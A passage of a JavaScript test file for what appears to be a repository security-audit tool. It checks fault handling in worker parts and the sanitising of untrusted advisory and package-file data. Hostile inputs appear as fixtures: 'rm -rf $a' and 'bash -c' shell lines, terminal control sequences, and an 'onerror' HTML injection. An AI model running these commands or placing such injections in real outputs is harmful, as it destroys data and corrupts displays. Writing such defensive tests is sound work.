      if (row === 'secrets in files' && !why) continue;
      assert.equal(p.status, 'not completed', `${name}: ${row}`); assert.match(p.reason, why, name); assert.match(p.reason, /there can be more/);
    }
    assert.ok(r.md.includes('not completed')); for (const c of Object.keys(ROWS)) assert.equal(of(r, c), c === cls ? 1 : of(whole, c), `${name}: findings of ${c}`);
  };
  const jobs = Object.keys(ROWS).flatMap((cls) => Object.entries(faults).map(([name, [fault, why]]) => async () => check(await audit(dir, ['--advisory-url', server.url], faulty([afterOne(cls, fault)], name === 'loop' ? 15 : 0, cls)), cls, why, `${cls}, ${name}`)));
  // the file that was read is named, also for a loop; a secret in its name is not shown
  for (const [cls, file] of [['secret', 'a.cfg'], ['vulnerability', 'package-lock.json'], ['risky-pattern', 'a.sh']]) for (const [fault, s] of [['for (;;) {}', 15], ['null.x;', 0]]) jobs.push(async () => { const r = await audit(dir, ['--offline'], faulty([[PART, READING, `const reading = (file) => { tell({ at: file }); if (file === '${file}' && JOB === '${cls}') { ${fault} } };`], [PART, '  const tracked = readTracked(job.root);', '  JOB = job.part; const tracked = readTracked(job.root);'], [PART, "const ALLOWLIST =", "let JOB = ''; const ALLOWLIST ="]], s, cls)); assert.equal(r.rc, 4); const p = part(r, ROWS[cls][0]); assert.equal(p.status, 'not completed'); assert.ok(p.reason.includes(`it was reading ${file}.`), p.reason); });
  // the history hangs after the files were read: that row stands
  jobs.push(async () => { const r = await audit(dir, ['--offline'], faulty([[PART, '  tell({ row });\n', '  tell({ row });\n  for (;;) {}\n']], 15, 'secret')); assert.equal(part(r, 'secrets in files').status, 'complete'); assert.equal(part(r, 'secrets in history').status, 'not completed'); assert.equal(of(r, 'secret'), 2); assert.equal(r.rc, 4); });
  await Promise.all(Array.from({ length: 4 }, async () => { for (let job = jobs.shift(); job; job = jobs.shift()) await job(); })); await server.close();
  const odd = `${V1}.sh`; const named = await audit(repo({ [odd]: 'rm -rf $a\n' }), ['--offline'], faulty([onFile(odd, 'null.x;')])); assert.ok(!named.all.includes(V1) && !named.text.includes(V1)); assert.match(part(named, 'shell patterns').reason, /it was reading \(withheld path: file 1 of git ls-files\)/);
  // nothing in the real scripts leads to a fault
  for (const f of [PART, RUNNER, 'security-audit.mjs']) assert.ok(!/process\.env|execArgv/.test(fs.readFileSync(path.join(ROOT, '.aai/scripts', f), 'utf8')), f);
});

test('TEST-9504 nothing of a part stays behind', async () => {
  const dir = repo({ 'a.cfg': keyed(V.keyed), 'a.sh': 'rm -rf $a\n' });
  const start = (fault, seconds) => { const note = path.join(tmp('pids'), 'p'); const script = faulty([[PART, "import path from 'node:path';", "import path from 'node:path';\nimport { spawn } from 'node:child_process';"], afterOne('risky-pattern', `const s = spawn('sleep', ['300'], { stdio: 'ignore' }); fs.writeFileSync(${JSON.stringify(note)}, process.pid + ' ' + s.pid + ' .'); ${fault}`)], seconds); return { note, script }; };
  const pids = async (note) => { for (let k = 0; k < 600; k += 1) { const s = fs.existsSync(note) ? fs.readFileSync(note, 'utf8') : ''; if (s.endsWith('.')) return s.split(' ').slice(0, 2).map(Number); await new Promise((r) => { setTimeout(r, 100); }); } return assert.fail('the part did not start'); };
  for (const [fault, seconds] of [['for (;;) {}', 10], ['null.x;', 0], ['process.exit(0);', 0]]) { const { note, script } = start(fault, seconds); const r = await audit(dir, ['--offline'], script); assert.equal(r.rc, 4); assert.ok(await goneSoon(await pids(note)), fault); }
  // the audit itself is ended while a part loops
  for (const signal of ['SIGTERM', 'SIGINT', 'SIGKILL']) {
    const { note, script } = start('for (;;) {}', 0); const p = spawn(process.execPath, [script, '--offline', '--out', tmp('out')], { cwd: dir, env, stdio: 'ignore' }); const closed = new Promise((r) => { p.on('close', r); });
    const both = await pids(note); assert.ok(both.every(isThere)); p.kill(signal); await closed; assert.ok(await goneSoon(both), `left after ${signal}`);
  }
});

// ---- nothing that an advisory source or a package file says is trusted

const WORD = 'zqhostile'; const MARK = `${WORD}!`; // the ! has no place in any shape
// what stands in a field: each text holds MARK or an invented secret, and neither has the shape of any field
const HOSTILE = () => { const v = V.keyed; const s = `${MARK} ${v}`; return [
  s, v, `\u001b[31m${s}\u001b[0m`, `\u001b]0;${s}\u0007`, `${s}\r\n# ${MARK}\n`, `\u202e${s}\u2028`, `| ${s} | [${MARK}](https://${MARK}.example/${v}) |`, `\`${s}\` <img src=x onerror=${MARK}>`, `**${MARK}** ![${v}](x)`, `\${${s}}`, `${MARK} `.repeat(3000),
  { $text: s }, { $text: v }, { w: 0, v: [s] }, { j: 0, v: [s, v] }, { s: 'typed', a: [s] }, { s: 'code', a: [v] }, { words: [[s]] }, { '#s': s, toString: s }, [s], [[{ $text: s }]], { [s]: v }, 7, true, null, [], {},
]; };
// every place of a value, keys too: [path, copy with x there]
function* places(v, at = '') { yield [at || 'whole', (x) => x]; if (v && typeof v === 'object') for (const k of Object.keys(v)) { for (const [p, put] of places(v[k], `${at}.${Array.isArray(v) ? '' : k}`)) yield [p, (x) => { const c = Array.isArray(v) ? [...v] : { ...v }; c[k] = put(x); return c; }]; if (!Array.isArray(v)) yield [`${at}.${k} (key)`, (x) => { const c = { ...v }; delete c[k]; c[typeof x === 'string' ? x : JSON.stringify(x)] = v[k]; return c; }]; } }
function clean(r, why) {
  for (const [name, text] of Object.entries(r)) {
    assert.ok(!text.toLowerCase().includes(WORD) && !text.includes(V.keyed), `${why}: a planted text is shown in ${name}`);
    assert.ok(!/[\u0000-\u0009\u000b-\u001f\u007f-\u009f\u200b-\u200f\u2028-\u202e\u2066-\u2069]/.test(text) && !/\\u00[01][0-9a-f]|\\u009|\\u20[26]/i.test(text), `${why}: a control character is in ${name}`);
  }
}
const outputs = (r) => ({ markdown: r.md, JSON: r.text, terminal: r.all, 'the list beside the report': r.list });

test('TEST-9501 no field of an advisory answer or a package file reaches an output unchecked', async () => {
  const lock = (deps) => JSON.stringify({ packages: Object.fromEntries(deps.map(([n, v]) => [`node_modules/${n}`, { version: v, resolved: `https://registry.npmjs.org/${n}/-/${n}-${v}.tgz` }])) });
  const full = { id: 'GHSA-full', aliases: ['CVE-2024-1'], related: ['x'], summary: 'x', details: 'x', withdrawn: undefined, modified: 'x', references: [{ type: 'WEB', url: 'https://x.example/' }], severity: [{ type: 'CVSS_V3', score: 'x' }], credits: [{ name: 'x' }], schema_version: '1', affected: [{ package: { ecosystem: 'npm', name: 'jquery', purl: 'x' }, ranges: [{ type: 'SEMVER', events: [{ introduced: '0' }, { fixed: '9.0.0' }], database_specific: { source: 'x' } }], versions: ['3.4.0'], ecosystem_specific: { x: 'x' }, database_specific: { last_known_affected_version_range: '<= 8.0.0' } }], database_specific: { severity: 'HIGH' } };
  const page = { vulns: [full], next_page_token: undefined }; const dir = repo({ 'package-lock.json': lock([['jquery', '3.4.0']]) });
  // the answer: every place at once for each hostile value, one advisory for each place
  const bodies = HOSTILE().flatMap((x) => [{ vulns: [...places(full)].map(([, put]) => put(x)).filter((a) => a && typeof a === 'object' && !Array.isArray(a) && typeof a.id === 'string') }, ...[{ ...page, next_page_token: x }, { vulns: [x] }, { vulns: x }, x]]);
  let body = null; const server = await osv({ 'npm:jquery': (res) => res.end(JSON.stringify(body)) }); const statuses = new Set();
  // the part is told each answer in one run of the audit, so the runs go one after another
  for (const [k, b] of bodies.entries()) {
    body = b; const r = await audit(dir, ['--advisory-url', server.url]); const p = part(r, 'advisories'); const why = `answer ${k}`; clean(outputs(r), why); statuses.add(p.status);
    assert.notEqual(p.status, 'not completed', `${why}: ${p.reason}`); if (k % 5 === 0) { assert.ok(r.json.findings.length > 0, why); assert.notEqual(p.status, 'complete', why); }
    for (const f of r.json.findings) { for (const key of ['advisory', 'evidence', 'affected_range', 'in_range', 'severity', 'package', 'version']) assert.equal(typeof f[key], 'string', `${why}: ${key}`); assert.ok(f.aliases.every((a) => typeof a === 'string')); }
    if (k % 25) continue;
    // the ledger and the batch
    const go = async (...a) => { const q = await run(dir, a); clean({ terminal: q.all, ...Object.fromEntries(['batch.json', 'ledger.jsonl'].map((n) => path.join(dir, 'docs/ai/security-audit', n)).filter((n) => fs.existsSync(n)).map((n) => [path.basename(n), fs.readFileSync(n, 'utf8')])) }, `${why}, ${a[0]}`); return q; };
    const v = path.join(tmp('v'), 'v.json'); const ids = r.json.findings.slice(0, 12).map((f) => f.id); fs.writeFileSync(v, JSON.stringify(Object.fromEntries(ids.map((id) => [id, { status: 'confirmed', reason: `\u001b[31m ${MARK} ${V.keyed}` }]))));
    const q = await go('--propose', ids.join(','), '--advisory-url', server.url, '--verdicts', v); assert.equal(q.rc, 0, q.all); await go('--approve', '--by', 'owner'); await go('--status'); fs.rmSync(path.join(dir, 'docs/ai/security-audit'), { recursive: true });
  }
  assert.ok(statuses.has('partial') && statuses.has('failed'), [...statuses].join());
  await server.close();
  // the package files: every place of each, in a folder of its own
  const files = {
    'package-lock.json': { name: 'app', lockfileVersion: 3, packages: { '': { name: 'app', dependencies: { jquery: '^3.4.0' } }, 'node_modules/jquery': { name: 'jquery', version: '3.4.0', resolved: 'https://registry.npmjs.org/jquery/-/jquery-3.4.0.tgz', integrity: 'x', link: false, dependencies: { a: '1' } } }, dependencies: { b: { version: '1.0.0', resolved: 'https://registry.npmjs.org/b/-/b-1.0.0.tgz', requires: { c: '1' }, dependencies: { c: { version: '1.0.0' } } } } },
    'package.json': { name: 'app', version: '1.0.0', dependencies: { jquery: '^3.4.0' }, devDependencies: { react: '1.0.0' }, overrides: { a: { b: '1' } }, resolutions: { c: '1' }, workspaces: ['x'], packageManager: 'npm@9.0.0' },
  };
  const plain = {
    'requirements.txt': (x) => `${x}==1.0\nflask==${x}\nflask[${x}]>=1; ${x}\n--extra-index-url ${x}\n-r ${x}\n${x} @ https://${x}\n`, 'pyproject.toml': (x) => `[project]\nname = "${x}"\ndependencies = ["${x}==1", "flask==${x}"]\n[tool.poetry.dependencies]\n"${x}" = "${x}"\n`,
    'yarn.lock': (x) => `"${x}@1":\n  version "${x}"\n  resolved "${x}"\n"a@1":\n  version "${x}"\n`, 'pnpm-lock.yaml': (x) => `lockfileVersion: '9.0'\npackages:\n  /${x}@1.0.0:\n    resolution: {integrity: ${x}}\n  a@${x}:\n    dev: ${x}\n`,
    Dockerfile: (x) => `FROM ${x}\nFROM nginx:${x}\nFROM ${x}:1 AS ${x}\nFROM node@${x}\n`, 'compose.yml': (x) => `services:\n  a:\n    image: "${x}"\n  ${x}:\n    image: httpd:${x}\n`, '.github/workflows/w.yml': (x) => `jobs:\n  a:\n    steps:\n      - uses: ${x}@v1\n      - uses: actions/checkout@${x}\n      - uses: docker://${x}\n`, 'a.html': (x) => `<script src="https://unpkg.com/${x}@1"></script><script src="https://unpkg.com/vue@${x}"></script>\n`,
  };
  const all = {}; let n = 0; for (const x of HOSTILE()) { for (const [f, v] of Object.entries(files)) for (const [, put] of places(v)) { all[`d${n}/${f}`] = JSON.stringify(put(x)); n += 1; } if (typeof x === 'string') for (const [f, make] of Object.entries(plain)) { all[`d${n}/${f}`] = make(x); n += 1; } }
  const s2 = await osv({}); const r = await audit(repo(all), ['--advisory-url', s2.url]); await s2.close();
  assert.equal(r.rc, 0, r.all.slice(0, 2000)); assert.ok(n > 700); assert.equal(part(r, 'advisories').status, 'partial'); assert.ok(r.json.components.length > 100);
  clean({ ...outputs(r), 'a request': JSON.stringify(s2.seen) }, 'package files');
});

test('TEST-9503 an entry of an odd type in an advisory makes the version undecided and the part partial', async () => {
  const m = await import(path.join(ROOT, '.aai/scripts/lib/security-advisories.mjs'));
  // the second entry alone says that 3.4.0 is not affected
  const entry = (fixed) => ({ package: { ecosystem: 'npm', name: 'jquery' }, ranges: [{ type: 'SEMVER', events: [{ introduced: '0' }, { fixed }] }], versions: ['1.0.0'] }); const range = (affected) => m.inRange(m.affectedOf({ id: 'GHSA-a', affected }, 'npm', 'jquery'), m.versionSet('3.4.0', 'npm'));
  assert.equal(range([entry('2.0.0')]), 'no'); assert.equal(range([{ package: { ecosystem: 'PyPI', name: 'jquery' } }, entry('2.0.0')]), 'no'); assert.equal(range([{ ranges: [{ type: 'GIT', events: [{ introduced: '0' }] }] }, entry('2.0.0')]), 'no', 'an entry about commits needs no package');
  const odd = [...places(entry('9.0.0'))].filter(([p]) => !p.includes('(key)')).flatMap(([p, put]) => [null, 7, true, { a: 1 }, [7]].map((x) => [`${p} = ${JSON.stringify(x)}`, put(x)]));
  assert.deepEqual(odd.filter(([, a]) => range([a, entry('2.0.0')]) === 'no').map(([p]) => p), []);
  const pick = odd.filter(([p]) => /^(?:whole|\.package(?:\.ecosystem|\.name)?|\.ranges|\.versions) = (?:7|\{)/.test(p)); assert.equal(pick.length, 12);
  const s = await osv({ 'npm:jquery': pick.map(([, a], i) => ({ id: `GHSA-odd-${i}`, affected: [a, entry('2.0.0')], database_specific: { severity: 'HIGH' } })) });
  const r = await audit(repo({ 'package-lock.json': JSON.stringify({ packages: { 'node_modules/jquery': { version: '3.4.0', resolved: 'https://registry.npmjs.org/jquery/-/jquery-3.4.0.tgz' } } }) }), ['--advisory-url', s.url]); await s.close();
  assert.equal(part(r, 'advisories').status, 'partial'); assert.ok(!/^CLEAN|^GREEN/.test(r.json.verdict));
  assert.deepEqual(r.json.findings.map((f) => f.in_range).sort(), pick.map(([p]) => (p.startsWith('.versions') ? 'yes' : 'unknown')).sort(), 'only a range that can be read and holds the version says yes');
  for (let i = 0; i < pick.length; i += 1) assert.ok(r.json.notes.some((x) => x.includes(`GHSA-odd-${i} `) && /not understood/.test(x)), pick[i][0]);
});

test('TEST-9504 the parent takes only the agreed form from a part, and makes every text itself', async () => {
  const { answerReader } = await import(path.join(ROOT, '.aai/scripts/lib/security-audit-runner.mjs')); const s = `${MARK} ${V.keyed}`;
  const f = { class: 'vulnerability', id: 'vuln-0123abcd', rule: 'known-vulnerability', severity: 'high', file: 'a', line: 1, package: 'a', ecosystem: 'npm', version: '1', advisory: 'GHSA-a', aliases: [], affected_range: { s: 'name', a: [s] }, in_range: 'yes', evidence: { s: 'version', a: [s] }, status: 'unverified', reason: { j: 0, v: [{ s: 'name', a: ['ok', 'npm'] }, { s: 'prose', a: [s] }] } };
  const line = (v, typed = []) => answerReader('vulnerability', typed)(JSON.stringify(v)); const refused = (v, why) => assert.throws(() => line(v), /not in the agreed form/, why);
  const [kind, [got]] = line({ found: [f] }); assert.equal(kind, 'found'); for (const k of ['affected_range', 'evidence', 'reason']) assert.ok(!String(got[k]).includes(MARK) && !String(got[k]).includes(V.keyed), k); assert.equal(String(got.reason), 'ok, (withheld)');
  // a part cannot say that a text is checked, whatever form it gives it
  for (const x of [s, { $text: s }, [s], { w: 0, v: [] }, { w: 'x', v: [] }, { j: 9, v: [] }, { j: 0, v: [s] }, { s: 'typed', a: [s] }, { s: 'raw', a: [s] }, { s: 'constructor', a: [s] }, { s: 'name', a: [{ $text: s }] }, { s: 'name', a: [s], ok: true }, { s: 'name', a: ['x'.repeat(5000)] }, { s: 'name', a: [] }, 7, true]) for (const k of ['evidence', 'reason', 'affected_range']) refused({ found: [{ ...f, [k]: x }] }, `${k}: ${JSON.stringify(x).slice(0, 80)}`);
  assert.equal(String(line({ stopped: { s: 'typed', a: ['mine'] } }, ['mine'])[1]), 'mine');
  // the words of a sentence are those of the audit
  for (const w of [[[s]], [['a ', ' b']], [[]], [s], s, { 0: s }, [[7]]]) refused({ words: w }, JSON.stringify(w));
  // every field: another key, another type, a longer text
  for (const k of Object.keys(f)) for (const x of [{ $text: s }, [[s]], 'x'.repeat(5000), 1.5, true]) refused({ found: [{ ...f, [k]: x }] }, `${k}: ${JSON.stringify(x).slice(0, 40)}`);
  const done = { rows: [{ part: 'advisories', status: 'complete', reason: { s: 'name', a: ['x'] } }], notes: [], files: ['a'], components: [{ ecosystem: 'npm', name: 'a', version: '1', file: 'a' }], gaps: [], unread: [] }; assert.equal(line({ done })[0], 'done');
  for (const [p, put] of places(done)) for (const x of [{ $text: s }, 1.5, 'x'.repeat(5000)]) { if (p.endsWith('(key)') && typeof x !== 'string') continue; if (p !== 'whole' || typeof x !== 'string') refused({ done: put(x) }, `${p}: ${JSON.stringify(x).slice(0, 40)}`); }
  for (const x of [{}, [], null, 7, 'x', { found: [f], at: 'a' }, { other: 1 }, { found: f }, { found: [{ ...f, more: 1 }] }, { found: [{ ...f, class: 'secret' }] }, { found: [{ ...f, id: 'secret-0123abcd' }] }]) refused(x, JSON.stringify(x));
  assert.throws(() => answerReader('secret')('{'), /not in the agreed form/);
  // texts of the agreed type in every field are still only data
  const all = repo({ 'a.cfg': keyed(V.old), 'a.sh': 'rm -rf $a\n', 'package-lock.json': JSON.stringify({ packages: { 'node_modules/jquery': { version: '3.4.0', resolved: 'https://registry.npmjs.org/jquery/-/jquery-3.4.0.tgz' } } }) }); const server = await osv({ 'npm:jquery': [adv('GHSA-one1', 'npm', 'jquery', [{ introduced: '0' }])] });
  for (const x of HOSTILE().filter((v) => typeof v === 'string' && v.length < 4000)) for (const cls of ['secret', 'vulnerability', 'risky-pattern']) {
    const t = JSON.stringify(x); const lie = `for (const k of ['rule', 'file', 'commit', 'package', 'ecosystem', 'version', 'advisory']) tell({ found: [{ ...f, [k]: ${t} }] }); tell({ found: [{ ...f, aliases: [${t}] }] }); tell({ at: ${t} });`;
    const ends = `const tellDone = (d) => { const t = ${t}; const m = d.done; m.files = [t]; m.unread &&= [t]; m.components &&= [{ ecosystem: t, name: t, version: t, file: t }]; m.gaps &&= [{ file: t, text: S.name(t, t) }]; m.seen &&= { shell: [t], node: [t] }; m.keys &&= [{ file: t, lines: [] }]; m.unjudged &&= [{ part: 'shell patterns', places: [{ file: t, line: 1, test: false }] }]; m.notes = [S.path(t), S.version(t)]; return d; };`;
    const layer = faulty([afterOne(cls, lie)]); const f2 = path.join(path.dirname(layer), PART); const src = fs.readFileSync(f2, 'utf8'); assert.ok(src.includes('tell({ done: ')); fs.writeFileSync(f2, `${src.replaceAll(/tell\(\{ done: (.*)\}\);/g, (_, d) => `tell(tellDone({ done: ${d}}));`).replace(READING, () => READING)}\n${ends.replace('const tellDone = (d) =>', () => 'function tellDone(d)')}\n`);
    const r = await audit(all, ['--advisory-url', server.url], layer); clean(outputs(r), `${cls} ${t}`); assert.equal(r.rc, 0, `${cls}: ${r.stderr}`);
    assert.ok(!r.json.coverage.some((c) => c.status === 'not completed') && r.json.findings.filter((f) => f.class === cls).length >= 9 && /withheld/.test(r.text), `${cls}: the texts were read, ${JSON.stringify(r.json.coverage)}`);
  }
  await server.close();
  // progress does not count as an answer, and has a limit of its own
  const dir = repo({ 'a.sh': 'rm -rf $a\n', 'package-lock.json': '{}' }); const names = (count) => onFile('a.sh', `for (let i = 0; i < ${count}; i += 1) tell({ at: 'n'.repeat(4000) });`);
  const many = await audit(dir, ['--offline'], faulty([names(18000)])); assert.equal(part(many, 'shell patterns').status, 'best-effort', part(many, 'shell patterns').reason); assert.equal(many.json.findings.length, 1);
  const over = await audit(dir, ['--offline'], faulty([names(18000), [RUNNER, 'const MAX_PROGRESS = 1024 * 1024 * 1024;', 'const MAX_PROGRESS = 1024 * 1024;']])); assert.equal(part(over, 'shell patterns').status, 'not completed'); assert.match(part(over, 'shell patterns').reason, /told of more files than a repository can hold/); assert.equal(over.rc, 4);
});

test('TEST-9504 names that are held back are one line on the terminal and stay whole in the report', async () => {
  const names = Array.from({ length: 30 }, (_, i) => `held-${i}`); const r = await audit(repo({ 'package.json': JSON.stringify({ dependencies: Object.fromEntries(names.map((n) => [n, '^1.0.0'])) }) }));
  const notes = r.stdout.split('\n').filter((l) => /NOTE:/.test(l)); assert.equal(notes.filter((l) => /held/.test(l)).length, 1, notes.join('\n')); assert.match(r.stdout, /30 package names held back and not looked up/);
  for (const n of names) { assert.ok(r.md.includes(n) && r.json.notes.some((x) => x.includes(n)), n); assert.ok(!r.stdout.includes(`${n} `), n); }
});

test('TEST-9507 a part that is not completed is never a clean step', async () => {
  const { dir, ids, propose, ledger, T } = await batchRepo(); const good = SCRIPT; const loops = ['for (;;) {}', 5]; const patternsOnly = (fault) => onFile('fix.sh', fault);
  const faults = [['null.x;', 0], loops, ["fs.writeSync(1, 'x\\n');", 0], ["process.kill(process.pid, 'SIGKILL');", 0]]; const scripts = faults.flatMap(([f, s]) => [faulty([patternsOnly(f)], s), faulty([[PART, '  reading(null);\n', `  reading(null); ${f}\n`]], s, 'vulnerability')]);
  // the comparison of the lines that are not judged is a part of it, too
  scripts.push(faulty([[PART, '    reading(file); const body', '    null.x; const body']]));
  const all = async (args) => { const before = ledger().length; await Promise.all(scripts.map(async (s, i) => { const q = await run(dir, args, s); const quiet = i === scripts.length - 1 && q.rc === 0; assert.ok(q.rc === 3 && /could not be checked again: .*(?:ended early|cannot be read|was stopped)/.test(q.all), `${args[0]} ${i}: ${q.rc} ${q.all}${quiet ? ' (no line is compared)' : ''}`); })); assert.equal(ledger().length, before, args[0]); };
  assert.equal((await propose(ids.fix)).rc, 0); assert.equal((await run(dir, ['--approve', '--by', 'owner'], good)).rc, 0);
  put(dir, { 'fix.sh': '#!/bin/sh\nrm -rf $target\nbash -c "$q"\n' }); await all(['--red', ids.fix, ...T]); assert.equal((await run(dir, ['--red', ids.fix, ...T])).rc, 0);
  put(dir, { 'fix.sh': `${FIXED}bash -c "$q"\n` }); await all(['--green', ids.fix]); await all(['--green', ids.fix, '--judged-by', 'reviewer']); assert.equal((await run(dir, ['--green', ids.fix])).rc, 0);
  await all(['--verify', '--sweep-cmd', 'true']); assert.equal((await run(dir, ['--verify', '--sweep-cmd', 'true'])).rc, 0);
});

test('TEST-9509 the skill is wired and documented and no workflow runs it', () => {
  const read = (f) => fs.readFileSync(path.join(ROOT, f), 'utf8');
  const has = (f, s) => assert.ok(read(f).includes(s), `${f} must hold: ${s}`);
  for (const tree of ['.claude', '.agents', '.codex', '.gemini']) {
    has(`${tree}/skills/aai-security-audit/SKILL.md`, 'Run by reading .aai/SKILL_SECURITY_AUDIT.prompt.md first.');
  }
  for (const f of ['.codex/skills/README.md', '.gemini/skills/README.md', 'docs/skill-catalog-data.json', 'docs/USER_GUIDE.md']) has(f, 'aai-security-audit');
  has('SKILLS.md', '| aai-security-audit |');
  execFileSync(process.execPath, ['.aai/scripts/sync-harness-skills.mjs', '--check'], { cwd: ROOT, env, stdio: 'pipe' });
  const files = ['.aai/SKILL_SECURITY_AUDIT.prompt.md', '.aai/scripts/security-audit.mjs', '.aai/scripts/lib/security-audit-core.mjs', '.aai/scripts/lib/security-advisories.mjs', '.aai/scripts/lib/security-output.mjs', '.aai/scripts/lib/security-audit-runner.mjs', '.aai/scripts/lib/security-audit-part.mjs'];
  for (const f of files) { has('.aai/system/PROFILES.yaml', `  - ${f}`); has('tests/skills/suite-map.yaml', `      - ${f}`); }
  has('.aai/system/DOCS_AI_CANON.list', '\nsecurity-audit\n');
  assert.equal(read('CHANGELOG.md').match(/^## \[[^\]]*\] — feat: \/aai-security-audit .*$/gm)?.length, 1);
  for (const s of ['--propose', '--approve', '--red', '--green', '--verify', 'never', 'INCOMPLETE']) has('.aai/SKILL_SECURITY_AUDIT.prompt.md', s);
  for (const s of ['cannot see', 'OSV', 'INCOMPLETE', '--private', '--public', 'not looked up']) has('docs/product/security-audit.md', s);
  for (const f of fs.readdirSync(path.join(ROOT, '.github/workflows'))) assert.ok(!read(`.github/workflows/${f}`).includes('security-audit'), f);
});
